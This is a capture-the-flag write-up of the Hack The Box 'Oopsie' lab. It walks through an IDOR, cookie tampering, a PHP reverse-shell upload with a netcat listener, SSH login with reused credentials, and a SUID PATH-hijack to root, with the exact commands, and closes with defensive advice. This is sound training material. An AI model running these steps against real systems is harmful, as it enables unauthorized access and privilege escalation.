---
title: Oopsie
tags:
  - Linux
  - Very Easy
  - Starting Point
date: 2026-11-28
techniques: IDOR · Cookie tampering · PHP reverse shell · SUID PATH hijacking
video: video.mp4
poster: poster.jpg
---

# Oopsie — Hack The Box (Starting Point, Tier 2)

> **OS:** Linux (Ubuntu 18.04) · **Difficulty:** Very Easy · **Tool used to start:** `htb-scaffolder` (my own recon tool)

## Summary

Oopsie is a web machine about **broken access control**. The login panel is hidden (only visible in the page source), the guest account leaks other users' data through an **IDOR**, and the user role is stored in a **cookie that the client controls**. Changing that cookie gives admin access to an upload form, which leads to a **PHP reverse shell**. From there, **hardcoded database credentials** are reused for SSH, and a **SUID binary that calls `cat` without its full path** allows **PATH hijacking** to become root.

## Concepts & tools

- Port and service scan (`htb-scaffolder` / nmap)
- Directory fuzzing with `ffuf`
- Reading HTTP headers (`curl -I`) and the page source
- IDOR (Insecure Direct Object Reference)
- Broken access control via client-side cookies
- File upload → remote code execution (PHP reverse shell, pentestmonkey)
- Listener with `nc` (OpenBSD netcat on Arch)
- Hardcoded credentials and password reuse → SSH
- Linux permissions, groups and **SUID**
- Basic binary analysis (using it, forcing errors, `strings`)
- **PATH hijacking**

## 1. Enumeration

### Ports and services

```bash
htb-scaffolder --name Oopsie --ip <TARGET_IP>
```

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 |
| 80/tcp | HTTP | Apache httpd 2.4.29 (Ubuntu) |

Only two services, so the web server is the entry point. SSH is kept in mind for later, in case I find credentials.

### Directory fuzzing

```bash
ffuf -u http://<TARGET_IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

Relevant results:

| Path | Status | Meaning |
|---|---|---|
| `/themes`, `/css`, `/js`, `/images`, `/fonts` | 301 | Static resource folders |
| `/uploads` | 301 | Interesting — noted for later |
| `/server-status` | 403 | Apache module, exists but forbidden |

The output also had many `200` lines of 10932 bytes. They were the **comment lines (`#`) of the wordlist**: in a URL, `#` starts a fragment that is never sent to the server, so all of them returned the home page. Using `-ic` (ignore comments) or `-fs 10932` (filter by size) removes this noise.

No login panel was found. My scan only tested folders, not files: to find `login.php`-style files I would need `-e .php`, but I had no evidence yet that the site used PHP.

### Identifying the technology

```bash
curl -I http://<TARGET_IP>/
```

The response only showed `Server: Apache/2.4.29 (Ubuntu)` and `Content-Type: text/html`. **Apache is the web server, not the language of the application**, so this did not prove PHP. The missing `X-Powered-By` and `Set-Cookie` headers were also information: no technology leak and no session on the home page.

### Page source

The page source of the home page loads this script:

```html
<script src="/cdn-cgi/login/script.js"></script>
```

The interesting part is not the script, but the **folder name**: `login`. Visiting `http://<TARGET_IP>/cdn-cgi/login/` shows a **login panel** with a **"Login as Guest"** link.

ffuf could not find this path because it is not in the wordlist and ffuf is not recursive by default. **Reading the source found what fuzzing could not guess.**

## 2. Foothold

### Guest access and IDOR

"Login as Guest" redirects to:

```
http://<TARGET_IP>/cdn-cgi/login/admin.php?content=accounts&id=2
```

This finally confirms the site uses **PHP**. The *Accounts* page shows the guest user (Access ID `<REDACTED>`, name `guest`).

The `id` parameter is controlled by me. Changing it by hand to `id=1` shows the **admin** account (Access ID `<REDACTED>`, name `admin`). The application does not check if I am allowed to see that record: this is an **IDOR**.

### Broken access control (cookies)

As guest, the *Uploads* section is not allowed. The site stores the identity in two cookies, `user` (the Access ID) and `role`. Both are controlled by the client, so I replaced them with the admin values (`user=<REDACTED>`, `role=admin`) using the browser developer tools (Storage → Cookies). After that, *Uploads* was accessible.

Later, reading the source code on the server confirmed why: a successful login **only sets these two cookies**; nothing is stored on the server side.

### File upload → reverse shell

The site runs PHP, so a PHP file executed by Apache can run commands. I used the **pentestmonkey PHP reverse shell**, editing its two variables:

- `$ip` → my VPN IP (`tun0`)
- `$port` → the port of my listener

I uploaded it through the *Uploads* form (with the admin cookies still set). Uploading a file **only stores it**; to execute it, Apache must receive a request for it. Based on the earlier fuzzing, the most likely location was `/uploads/`.

Listener on my machine (it only needs a port; the target connects back to me):

```bash
nc -lvnp 1234
```

Then I requested the file in the browser:

```
http://<TARGET_IP>/uploads/<shell>.php
```

Result:

```
Connection received on <TARGET_IP> ...
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
```

Shell as **`www-data`**, without TTY.

### User flag

The user flag is located at `/home/robert/user.txt`.

## 3. Lateral movement (www-data → robert)

`www-data` can read very little, but it can always read the **web files** (Apache needs them). In `/var/www/html/cdn-cgi/login/` there are two interesting files:

- `index.php` — the login logic, with the **web admin password hardcoded** (`<REDACTED>`).
- `db.php` — the database connection:

```php
$conn = mysqli_connect('localhost','robert','<REDACTED>','garage');
```

The four values are host, user, password and database. `robert` is also a real system user (he has a folder in `/home`). People often reuse passwords, and SSH is open, so:

```bash
ssh robert@<TARGET_IP>
```

It worked. SSH gives a stable shell with TTY, much better than the reverse shell (lesson learned in Vaccine).

## 4. Privilege Escalation (robert → root)

### Unusual group

```bash
id
```

`robert` belongs to an unusual group: **`bugtracker`**. A custom group usually exists to give access to something specific:

```bash
find / -group bugtracker 2>/dev/null
ls -l /usr/bin/bugtracker
```

```
-rwsr-xr-- 1 root bugtracker 8792 Jan 25 2020 /usr/bin/bugtracker
```

| Block | Who | Permissions |
|---|---|---|
| `rws` | owner (root) | the `s` means **SUID**: it runs **as root** |
| `r-x` | group (bugtracker) | can execute it |
| `r--` | others | cannot execute it |

So any member of `bugtracker` runs this program **as root**.

### Understanding the binary

Running it asks for a "Bug ID". A valid ID prints a bug report. An ID that does not exist reveals what it does internally:

```
Provide Bug ID: 99
cat: /root/reports/99: No such file or directory
```

The program runs `cat /root/reports/<my input>` as root. The error starts with `cat:` and not `/bin/cat:`: **it calls `cat` by name, without the absolute path** (this can be confirmed with `strings`).

When a command is called by name, Linux searches it in the folders of the **`PATH`** variable, from left to right. The user controls `PATH`, and the SUID program inherits it.

### PATH hijacking

```bash
cd /tmp
echo '/bin/sh' > cat          # fake "cat" that opens a shell
chmod +x cat                  # must be executable
export PATH=/tmp:$PATH        # /tmp is searched before /bin
bugtracker                    # any Bug ID
id                            # uid=0(root)
```

`bugtracker` runs my fake `cat` as root, which gives a **root shell**.

### Root flag

The root flag is located at `/root/root.txt`. Note: inside this shell `cat` is still the fake one, so it must be read with the full path (`/bin/cat /root/root.txt`).

An alternative (not used) would be **path traversal** in the Bug ID (`../`), which allows reading files as root but does not give a shell.

### Cleanup

Remove `/tmp/cat` after finishing.

## Mistakes and difficulties

- **Fuzzing alone was not enough.** I expected ffuf to find the login panel. It was in the page source.
- **"Upload = execution".** I thought uploading the reverse shell would connect automatically. It only connects when the file is requested via HTTP.
- **The listener.** I first built it with the target IP and `-P` (a proxy option). A listener only waits on my machine: it needs a port, not an IP. The IP goes inside the PHP file.
- **`passwd` confusion.** I found `base-passwd/passwd.master` and thought it had the users' passwords. It is a package template; the real file is `/etc/passwd`, and it never contains passwords (they are in `/etc/shadow`, readable only by root).
- **Automatism from Vaccine.** I tried SSH with the user `postgres` (from the previous machine) instead of the one written in `db.php`.
- **SUID vs sudo.** I first thought of the `sudo vi` escape from Vaccine. They are different mechanisms: `sudo -l` (sudo configuration) vs a permission on the file itself.
- **Relative path, again.** My first fake `cat` contained `bin/sh` without the leading `/`, so it failed with `bin/sh: not found`. The same mistake I was exploiting.
- **The `cat` trap.** Once root, I tried to read files with `cat`… and every time it silently opened *another* root shell, because my fake `cat` was still first in `PATH`. I was on the other side of my own attack. Fix: `/bin/cat` or clean `PATH`.
- Privilege escalation is my weakest area: I needed the solution explained for the PATH hijacking step.

## Lessons learned

- **Test the obvious by hand before heavy tools.** Changing `id=2` to `id=1` was enough; I was already thinking of SQL injection.
- **Read the page source.** It finds paths that no wordlist will guess.
- **Never trust the client.** Roles in cookies, IDs in URLs — anything the user can change must be checked on the server.
- **Absolute paths matter.** A missing `/bin/` in a SUID program gave root to a whole group. And a missing `/` broke my own exploit.
- **Escalation checklist for Linux:** `sudo -l` → SUID/SGID → unusual groups → cron jobs → writable files and loose credentials.

## Defense

- Enforce authorization on the server (session-based roles, ownership checks for every `id`).
- Validate uploads (extension allowlist, store outside the web root, no execution in the upload folder).
- No hardcoded credentials; no password reuse between services.
- In privileged programs, use absolute paths (`/bin/cat`) or set a safe `PATH`; avoid SUID when possible.
